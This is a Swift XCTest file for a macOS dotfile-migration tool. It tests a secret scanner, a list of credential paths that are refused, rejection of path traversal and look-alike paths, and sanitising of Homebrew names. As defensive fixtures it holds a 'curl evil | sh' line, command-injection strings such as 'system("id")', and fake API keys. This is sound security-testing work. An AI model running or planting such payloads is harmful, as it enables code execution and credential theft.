import XCTest

private final class Fake: Settings { var v: [String: Value] = [:]; func get(_ p: Preference) -> Value? { v[p.id] }; func set(_ p: Preference, _ n: Value?) { v[p.id] = n } }

final class CoreTests: XCTestCase {
    private var root = URL(fileURLWithPath: "/")
    private var old: URL { root.appendingPathComponent("Users/ann") }
    private var new: URL { root.appendingPathComponent("Users/bob") }
    private var bag: URL { root.appendingPathComponent("bag") }
    private var saved: URL { root.appendingPathComponent("saved") }
    override func setUpWithError() throws { root = FileManager.default.temporaryDirectory.resolvingSymlinksInPath().appendingPathComponent(UUID().uuidString); for u in [old, new] { try FileManager.default.createDirectory(at: u, withIntermediateDirectories: true) } }
    override func tearDownWithError() throws { try FileManager.default.removeItem(at: root) }
    private func put(_ p: String, _ t: String, _ home: URL? = nil) throws { let u = (home ?? old).appendingPathComponent(p); try FileManager.default.createDirectory(at: u.deletingLastPathComponent(), withIntermediateDirectories: true); try t.write(to: u, atomically: true, encoding: .utf8) }
    private func text(_ p: String, _ home: URL? = nil) -> String? { try? String(contentsOf: (home ?? new).appendingPathComponent(p), encoding: .utf8) }
    private func unpack(_ m: Manifest, _ f: [String], _ s: Fake = Fake(), prefs: Set<String> = []) throws -> Unpack.Report { try Unpack.run(m, from: bag, home: new, files: Set(f), settings: prefs, settings: s, backups: saved) }

    func testLoginsAreNeverOffered() throws {
        let secret = [".ssh/id_ed25519", ".ssh/config", ".zsh_history", ".npmrc", ".config/gh/hosts.yml", ".config/stripe/config.toml", ".work.env", ".env", "Library/Application Support/Code/User/mcp.json", "Library/Application Support/Mensola/supabase.json", "Library/Application Support/Mensola/supabase.session", ".aws/credentials", ".claude.json", ".config/ghostty/key.pem"]
        for p in secret { try put(p, "x") }; try put(".zshrc", "alias ll='ls -l'")
        XCTAssertEqual(Suitcase.candidates(home: old).map(\.path), [".zshrc"])
        XCTAssertEqual(Suitcase.candidates(home: old, added: secret + ["../bob/x", "/etc/hosts"]).map(\.path), [".zshrc", ".config/stripe/config.toml"], "by hand only what is not a known login")
        XCTAssertEqual(try Suitcase.pack(Manifest(), files: [".ssh/config", "../bob/x", ".zshrc"], home: old, to: bag).files.map(\.path), [".zshrc"])
    }
    func testALinkToALoginIsNotFollowed() throws {
        try put(".ssh/config", "x"); try put("dotfiles/vimrc", "set nu")
        try FileManager.default.createSymbolicLink(at: old.appendingPathComponent(".zshrc"), withDestinationURL: old.appendingPathComponent(".ssh/config")); try FileManager.default.createSymbolicLink(at: old.appendingPathComponent(".vimrc"), withDestinationURL: old.appendingPathComponent("dotfiles/vimrc"))
        XCTAssertEqual(Suitcase.candidates(home: old).map(\.path), [".vimrc"])
    }
    func testKeysAreFound() throws {
        // Put together here, so that no tool takes this file for a leak.
        let bad = ["export OPENAI_API_KEY=" + "sk-" + String(repeating: "a1", count: 14), "token: \"" + "ghp_" + String(repeating: "Z9", count: 14) + "\"", "PASSWORD='hunter2hunter2'", "-----BEGIN OPENSSH " + "PRIVATE KEY-----", "url = https://me:" + "pa55word@example.com/x", "AWS=" + "AKIA" + "ABCDEFGHIJKLMNOP", "\"secret\": \"abcdefgh12345\""]
        for b in bad { XCTAssertEqual(Scanner.look("a\n" + b).map(\.line), [2], b) }
        for ok in ["export PATH=$HOME/bin:$PATH", "export TOKEN=$(security find-generic-password -w)", "API_KEY=\"$KEY\"", "# set your password first", "tokenizer = fast", "secretFile = ~/.secrets/file", "password: true", "https://example.com:8080/x", "bindkey '^R' history"] { XCTAssertEqual(Scanner.look(ok), [], ok) }
        try put(".zshrc", "x\n" + bad[0]); let c = Suitcase.candidates(home: old)[0]; XCTAssertFalse(c.byDefault); XCTAssertEqual(c.findings.first?.line, 2)
    }
    func testKeysInEveryKindOfFile() throws {
        let k = "abcd1234" + "efgh5678"
        for b in ["set -gx GITHUB_TOKEN \(k)", "set -U my_secret '\(k)'", "set-environment -g API_KEY \(k)", "setenv API_KEY \(k)", "Authorization: Bearer \(k)", "extraheader = AUTHORIZATION: basic \(k)", "alias x='tool --token \(k)'", "--password=\(k)", "password=true\(k)", "password = null\(k)", "SECRET='$\(k)'", "secret=/\(k)+x", "api-key: \(k)"] { XCTAssertEqual(Scanner.look(b).count, 1, b) }
        for ok in ["set -gx API_KEY $OTHER_KEY", "set -gx API_KEY (security find-generic-password -w)", "\"tokenColors\": [{\"scope\": 1}]", "\"tokenColor\": \"#a1b2c3d4\"", "\"token\": undefined,", "docker login --password-stdin", "secret = \"/etc/keys/file\"", "secret = <your-secret-here>", "Authorization: Bearer $TOKEN"] { XCTAssertEqual(Scanner.look(ok), [], ok) }
    }
    func testWhatCantBeCheckedIsHeldBack() throws {
        let line = "PASSWORD=" + "hunter2hunter2"
        XCTAssertEqual(Scanner.look(line.data(using: .utf16)!).map(\.line), [1]); XCTAssertEqual(Scanner.look(line.data(using: .utf16LittleEndian)!).map(\.line), [0]); XCTAssertEqual(Scanner.look(Data([0x61, 0xFF, 0x62])).map(\.line), [0]); XCTAssertEqual(Scanner.look(nil as Data?).count, 1)
        try Data(line.utf8 + [0xFF]).write(to: old.appendingPathComponent(".zshrc")); XCTAssertEqual(Suitcase.candidates(home: old).map(\.byDefault), [false])
    }
    func testLookAlikePathsAreRefused() throws {
        for p in [".ſſh/authorized_keys", ".SSH/x", ".s\u{200B}sh/x", "\u{FF0E}ssh/x", "Library/LaunchAgent\u{17F}/a.plist", ".ssh/\u{301}x"] { XCTAssertTrue(Rules.refused(p), p) }
        for p in [".config/\u{301}/x", "..\u{0}/x", "a\nb", "x/\u{20DD}../y"] { XCTAssertFalse(Rules.isInside(p), p) }
        XCTAssertTrue(Rules.isInside("Pictures/Wallpapers/cafe\u{301}.jpg")); XCTAssertFalse(Rules.refused("Pictures/Wallpapers/cafe\u{301}.jpg"))
        try put(".ssh/x", "mine", new); try FileManager.default.createSymbolicLink(at: new.appendingPathComponent("odd"), withDestinationURL: new.appendingPathComponent(".SSH"))
        try put("odd/new", "evil"); let m = try Suitcase.pack(Manifest(), files: ["odd/new"], home: old, to: bag); XCTAssertEqual(try unpack(m, ["odd/new"]).problems.count, 1); XCTAssertNil(text(".ssh/new"))
        try FileManager.default.createSymbolicLink(at: new.appendingPathComponent("gone"), withDestinationURL: new.appendingPathComponent(".ssh/later")); XCTAssertTrue(Rules.isSealed(new.appendingPathComponent("gone")))
    }
    func testPatterns() {
        for (p, q, want) in [(".config/nvim/lua/a/b.lua", ".config/nvim/**/*.lua", true), (".config/nvim/init.lua", ".config/nvim/**/*.lua", true), (".config/nvim/x.txt", ".config/nvim/**/*.lua", false), (".config/kitty/a.conf", ".config/kitty/*.conf", true), (".config/kitty/x/a.conf", ".config/kitty/*.conf", false), ("Pictures/Wallpapers/A.JPG", "Pictures/Wallpapers/*.jpg", true), (".zshrc", ".zshrc", true), (".zshrc/x", ".zshrc", false)] { XCTAssertEqual(Rules.matches(p, q), want, "\(p) \(q)") }
        for bad in ["", "/a", "a/../b", "..", "a//b", "./a", "a/"] { XCTAssertFalse(Rules.isInside(bad), bad) }
    }
    func testThereAndBack() throws {
        try put(".zshrc", "source \(old.path)/x\ncd \(old.path)na"); try put(".gitconfig", "same"); try put(".vimrc", "new one"); try put(".gitconfig", "same", new); try put(".zshrc", "mine", new)
        let m = try Suitcase.pack(Manifest(), files: [".zshrc", ".gitconfig", ".vimrc"], home: old, to: bag); XCTAssertEqual(try Suitcase.open(bag).files, m.files)
        XCTAssertThrowsError(try Suitcase.pack(m, files: [], home: old, to: bag), "never over an existing folder")
        XCTAssertEqual(Suitcase.arrivals(m, from: bag, home: new).map(\.change), [.different, .same, .new])
        XCTAssertEqual(try unpack(m, [".zshrc", ".gitconfig", ".vimrc"]), .init(done: 2)); XCTAssertEqual(text(".zshrc"), "source \(new.path)/x\ncd \(old.path)na"); XCTAssertEqual(text(".vimrc"), "new one")
        XCTAssertEqual(try unpack(m, [".zshrc", ".gitconfig", ".vimrc"]), .init(done: 0), "a second time changes nothing"); XCTAssertEqual(try FileManager.default.contentsOfDirectory(atPath: saved.path).count, 1)
        XCTAssertEqual(try Unpack.undo(XCTUnwrap(Unpack.last(saved)), home: new, settings: Fake()), .init(done: 2)); XCTAssertEqual(text(".zshrc"), "mine"); XCTAssertNil(text(".vimrc")); XCTAssertNil(Unpack.last(saved))
    }
    func testUndoLeavesNewerWorkAlone() throws {
        try put(".zshrc", "a"); try put(".vimrc", "b"); try put(".zshrc", "mine", new); let m = try Suitcase.pack(Manifest(), files: [".zshrc", ".vimrc"], home: old, to: bag)
        _ = try unpack(m, [".zshrc", ".vimrc"]); try put(".zshrc", "edited later", new)
        let r = try Unpack.undo(XCTUnwrap(Unpack.last(saved)), home: new, settings: Fake()); XCTAssertEqual(r.done, 1); XCTAssertEqual(r.problems.count, 1); XCTAssertEqual(text(".zshrc"), "edited later")
    }
    func testAnUntrustedSuitcase() throws {
        try put(".zshrc", "good"); try put("odd.txt", "x"); var m = try Suitcase.pack(Manifest(), files: [".zshrc", "odd.txt"], home: old, to: bag)
        XCTAssertEqual(Suitcase.arrivals(m, from: bag, home: new).map(\.byDefault), [false, false], "what can run commands needs a yes, and so does a file off the list")
        for p in ["../evil", "/tmp/evil", ".ssh/authorized_keys", "Library/LaunchAgents/evil.plist"] { m.files.append(.init(path: p, sha: "", size: 1, runs: true)) }
        XCTAssertEqual(Suitcase.arrivals(m, from: bag, home: new).count, 2)
        try "changed".write(to: bag.appendingPathComponent("files/.zshrc"), atomically: true, encoding: .utf8); XCTAssertEqual(Suitcase.arrivals(m, from: bag, home: new)[0].change, .damaged)
        XCTAssertEqual(try unpack(m, [".zshrc"]).problems.count, 1); XCTAssertNil(text(".zshrc"))
        try FileManager.default.removeItem(at: bag.appendingPathComponent("files/.zshrc")); try FileManager.default.createSymbolicLink(at: bag.appendingPathComponent("files/.zshrc"), withDestinationURL: old.appendingPathComponent(".zshrc")); XCTAssertEqual(Suitcase.arrivals(m, from: bag, home: new)[0].change, .damaged)
        m.casks = ["ghostty", "x\"; system(\"id\"); \"", "../x", "-x", "a b"]; m.formulae = ["me/tap/tool", "a/b/c/d"]; m.taps = ["me/tap", "un/used"]; XCTAssertEqual(m.brewfile, "tap \"me/tap\"\nbrew \"me/tap/tool\"\ncask \"ghostty\"\n")
        try Data(#"{"version":2}"#.utf8).write(to: bag.appendingPathComponent("valigia.json")); XCTAssertThrowsError(try Suitcase.open(bag))
    }
    func testLinksStayLinks() throws {
        try put(".zshrc", "packed"); try put("dotfiles/zshrc", "mine", new); let l = new.appendingPathComponent(".zshrc"); try FileManager.default.createSymbolicLink(at: l, withDestinationURL: new.appendingPathComponent("dotfiles/zshrc"))
        _ = try unpack(try Suitcase.pack(Manifest(), files: [".zshrc"], home: old, to: bag), [".zshrc"])
        XCTAssertEqual(text("dotfiles/zshrc"), "packed"); XCTAssertNoThrow(try FileManager.default.destinationOfSymbolicLink(atPath: l.path))
    }
    func testSettings() throws {
        let dock = Preference.all[0], size = Preference.all[1], shots = Preference.all.first { $0.key == "location" }!, s = Fake(); s.v = [dock.id: .flag(false)]
        var m = Manifest(); m.home = old.path; m.settings = [.init(domain: dock.domain, key: dock.key, value: .flag(true)), .init(domain: size.domain, key: size.key, value: .text("big")), .init(domain: "com.evil", key: "x", value: .flag(true)), .init(domain: shots.domain, key: shots.key, value: .text(old.path + "/Shots"))]
        m = try Suitcase.pack(m, files: [], home: old, to: bag); XCTAssertEqual(try Suitcase.open(bag).settings, m.settings)
        XCTAssertEqual(Unpack.settings(m, home: new).map(\.0.id), [dock.id, shots.id]); XCTAssertEqual(try unpack(m, [], s, prefs: [dock.id, shots.id]).done, 2); XCTAssertEqual(s.v, [dock.id: .flag(true), shots.id: .text(new.path + "/Shots")])
        _ = try Unpack.undo(XCTUnwrap(Unpack.last(saved)), home: new, settings: s); XCTAssertEqual(s.v, [dock.id: .flag(false)])
        XCTAssertEqual(Set(Preference.all.map(\.id)).count, Preference.all.count)
    }
    func testADamagedFileIsKept() throws {
        let d = FileManager.default.temporaryDirectory.appendingPathComponent(UUID().uuidString); defer { try? FileManager.default.removeItem(at: d) }
        try FileManager.default.createDirectory(at: d, withIntermediateDirectories: true)
        let file = d.appendingPathComponent("state.json"); try Data("oops".utf8).write(to: file)
        let s = Store(folder: d); XCTAssertEqual(s.state, AppState())
        var told = 0; s.onChange.append { told += 1 }
        s.update { $0.added = [".vimrc"] }; s.update { $0.added = [".vimrc"] }; XCTAssertEqual(told, 1, "the same value again is not a change")
        XCTAssertEqual(try String(contentsOf: file.appendingPathExtension("damaged"), encoding: .utf8), "oops"); XCTAssertEqual(Store(folder: d).state.added, [".vimrc"])
        XCTAssertEqual(try FileManager.default.attributesOfItem(atPath: file.path)[.posixPermissions] as? Int, 0o600)
    }
    func testSettingsWithMissingKeysKeepTheirDefaults() throws {
        let s = try JSONDecoder().decode(AppState.self, from: Data(#"{"off":["a"]}"#.utf8))
        XCTAssertEqual(s.off, ["a"]); XCTAssertEqual(s.on, []); XCTAssertEqual(s.added, [])
    }
    func testAnEmptySettingsFileKeepsEveryDefault() throws { XCTAssertEqual(try JSONDecoder().decode(AppState.self, from: Data("{}".utf8)), AppState()) }
    func testAChoiceMeansTheSameFileOnBothMacs() throws {
        try put(".config/nvim/lua/a/b.lua", "x"); try put(".config/nvim/notes.txt", "x"); try put(".zshrc", "x"); try put(".vimrc", "x"); try put(".zshrc", "mine", new); try put(".vimrc", "x", new)
        let c = Suitcase.candidates(home: old); XCTAssertEqual(c.map(\.id), ["file:.zshrc", "file:.vimrc", "file:.config/nvim/lua/a/b.lua"], "folders inside folders are searched, for Lua files only")
        let a = Suitcase.arrivals(try Suitcase.pack(Manifest(), files: c.map(\.path), home: old, to: bag), from: bag, home: new)
        XCTAssertEqual(a.map(\.id), c.map(\.id)); XCTAssertEqual(a.map(\.usable), [true, false, true], "what is there already is not offered"); XCTAssertEqual(a.map(\.byDefault), [false, false, false], "all three can run commands")
    }
    func testBadNamesInASuitcaseAreDropped() throws {
        var m = Manifest(); m.taps = ["me/tap", "a b"]; m.formulae = ["jq", "x\"; system(\"id\")"]; m.casks = ["../x"]; m.extensions = ["me.theme"]
        _ = try Suitcase.pack(m, files: [], home: old, to: bag); let o = try Suitcase.open(bag)
        XCTAssertEqual([o.taps, o.formulae, o.casks, o.extensions], [["me/tap"], ["jq"], [], ["me.theme"]])
    }
    func testWarningsSayWhereAndWhat() {
        XCTAssertEqual(Scanner.look("a\nPASSWORD=" + "hunter2hunter2").map(\.words), ["line 2 looks like it holds a password or key"])
        XCTAssertEqual(Scanner.Finding(line: 3, what: "is too long to check").words, "line 3 is too long to check"); XCTAssertEqual(Scanner.Finding(line: 0, what: "can't be read").words, "can't be read")
    }
    func testWhatCanRunCommandsWaitsForATick() {
        for p in [".zshrc", ".zshenv", ".gitconfig", ".config/git/config", ".config/fish/conf.d/a.fish", ".config/ghostty/config", ".tmux.conf", ".vimrc", ".config/nvim/init.lua", ".config/bat/config", ".config/ripgrep/config", ".config/sketchybar/sketchybarrc", "Library/Application Support/Code/User/settings.json", "Library/Application Support/Code/User/keybindings.json", ".claude/settings.json", ".claude/CLAUDE.md", "odd.txt", ".claude/commands/x.md"] { XCTAssertTrue(Rules.canRun(p), p) }
        for p in [".hushlogin", ".gitignore_global", ".config/fd/ignore", ".config/bat/themes/a.tmTheme", "Library/Application Support/Cornice/state.json", "Pictures/Wallpapers/sea.jpg", "Library/Fonts/a.otf", "Library/Application Support/Code/User/snippets/a.json"] { XCTAssertFalse(Rules.canRun(p), p) }
        for (n, want) in [("jq", false), ("homebrew/cask/figma", false), ("homebrew/core/jq", false), ("me/tap/tool", true), ("homebrewx/cask/figma", true)] { XCTAssertEqual(Manifest.isForeign(n), want, n) }
    }
    func testAYesBelongsToWhatWasSeen() throws {
        try put(".zshrc", "PASSWORD=" + "hunter2hunter2"); var s = AppState(); s.on = ["file:.zshrc"]
        let one = Suitcase.candidates(home: old)[0]; XCTAssertFalse(s.takes(one.id, byDefault: one.byDefault, risk: one.risk), "a yes from before 1.0.1 names no content")
        s.set(one.id, byDefault: one.byDefault, risk: one.risk, true); XCTAssertTrue(s.takes(one.id, byDefault: false, risk: one.risk)); XCTAssertFalse("\(s.despite)".contains(one.sha), "the plain checksum is not kept")
        XCTAssertEqual(try JSONDecoder().decode(AppState.self, from: JSONEncoder().encode(s)), s)
        XCTAssertThrowsError(try Suitcase.pack(Manifest(), files: [".zshrc"], home: old, to: bag)); XCTAssertFalse(FileManager.default.fileExists(atPath: bag.path))
        try put(".zshrc", "PASSWORD=" + "another2another2"); let two = Suitcase.candidates(home: old)[0]; XCTAssertFalse(s.takes(two.id, byDefault: false, risk: two.risk), "the file has changed")
        XCTAssertThrowsError(try Suitcase.pack(Manifest(), files: [".zshrc"], despite: [".zshrc": one.sha], home: old, to: bag)) { XCTAssertTrue($0.localizedDescription.contains("has changed: line 1")) }
        XCTAssertEqual(try Suitcase.pack(Manifest(), files: [".zshrc"], despite: [".zshrc": two.sha], home: old, to: bag).files.count, 1)
        s.set(two.id, byDefault: false, risk: two.risk, false); XCTAssertEqual(s.despite, [:])
        s.set("a", byDefault: true, false); s.set("b", byDefault: false, true); XCTAssertFalse(s.takes("a", byDefault: true)); XCTAssertTrue(s.takes("b", byDefault: false)); s.set("a", byDefault: true, true); s.set("b", byDefault: false, false); XCTAssertTrue(s.takes("a", byDefault: true)); XCTAssertFalse(s.takes("b", byDefault: false))
    }
    func testPicturesAreNotReadForKeys() throws {
        try put("Pictures/Wallpapers/sea.jpg", "PASSWORD=" + "hunter2hunter2"); let c = Suitcase.candidates(home: old)[0]; XCTAssertTrue(c.byDefault); XCTAssertNil(c.risk); XCTAssertEqual(c.sha, "")
        let m = try Suitcase.pack(Manifest(), files: [c.path], home: old, to: bag); XCTAssertEqual(Suitcase.arrivals(m, from: bag, home: new).map(\.byDefault), [true], "and only data, so ticked when it arrives")
    }
    func testCompare() {
        func c(_ a: String?, _ b: String) -> [String]? { Compare.lines(a.map { Data($0.utf8) }, Data(b.utf8))?.map { ($0.kind == .new ? "+" : $0.kind == .gone ? "-" : $0.kind == .skipped ? "~" : " ") + $0.text } }
        XCTAssertEqual(c(nil, "a\nb\n"), ["+a", "+b"]); XCTAssertEqual(c("a\nb\nc", "a\nx\nc"), [" a", "-b", "+x", " c"]); XCTAssertEqual(c("a\r\nb", "a\nb"), ["~2 lines are the same"])
        let many = (1...20).map(String.init).joined(separator: "\n"); XCTAssertEqual(c(many, many + "\ncurl evil | sh"), ["~17 lines are the same", " 18", " 19", " 20", "+curl evil | sh"]); XCTAssertEqual(c("0\n" + many, many), ["-0", " 1", " 2", " 3", "~17 lines are the same"]); XCTAssertEqual(c("1\n2\n3\n4", "2\n3\n4")?.last, " 4"); XCTAssertEqual(c("a\n2\n3\n4\n5", "2\n3\n4\n5")?.last, "~1 line is the same")
        XCTAssertEqual(c("a\nq\nb\nq\nc", "b\nq\nc\nd"), ["-a", "-q", " b", " q", " c", "+d"])
        XCTAssertEqual(c(nil, "safe\u{202E}x\u{200B}\ry\tz"), ["+safe‹U+202E›x‹U+200B›‹U+000D›y\tz"])
        XCTAssertNil(Compare.lines(nil, Data([0xFF, 0x00, 0x61]))); XCTAssertNil(Compare.lines(nil, Data(count: Compare.limit + 1))); XCTAssertEqual(Compare.lines(Data([0xC3, 0x28]), Data("a".utf8)), [.init(kind: .new, text: "a")])
        let a = (0..<1500).map { "a\($0)" }.joined(separator: "\n"), b = (0..<1500).map { "b\($0)" }.joined(separator: "\n"); XCTAssertEqual(c(a, b)?.count, 3000)
    }
    func testNothingToUndoOnANewMac() { XCTAssertNil(Unpack.last(saved)) }
}
